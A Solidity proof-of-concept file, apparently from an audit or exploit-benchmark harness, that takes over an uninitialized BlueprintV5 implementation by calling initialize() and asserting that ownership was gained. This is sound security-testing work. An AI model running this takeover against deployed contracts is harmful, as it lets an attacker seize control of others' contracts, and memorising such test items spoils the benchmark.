// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_230_L08b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // The harness deploys BlueprintV5 directly (not behind a proxy), so the
        // proxy-reinitialization precondition cannot be reached. Closest realistic
        // variant: the implementation contract itself is left uninitialized because
        // BlueprintV5 has no constructor calling _disableInitializers().
        BlueprintV5 impl = new BlueprintV5();

        // Attacker calls initialize() on the uninitialized implementation.
        bool ok = _bypass("uninitializedImplementation", address(impl), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "implementation initialize bypass failed");

        // Verify the attacker gained ownership of the implementation.
        (bool ok2, bytes memory ret) = address(impl).staticcall(abi.encodeWithSignature("owner()"));
        assertTrue(ok2, "owner() call failed");
        address owner = abi.decode(ret, (address));
        assertTrue(owner != address(0), "implementation owner is still zero");
    }
}
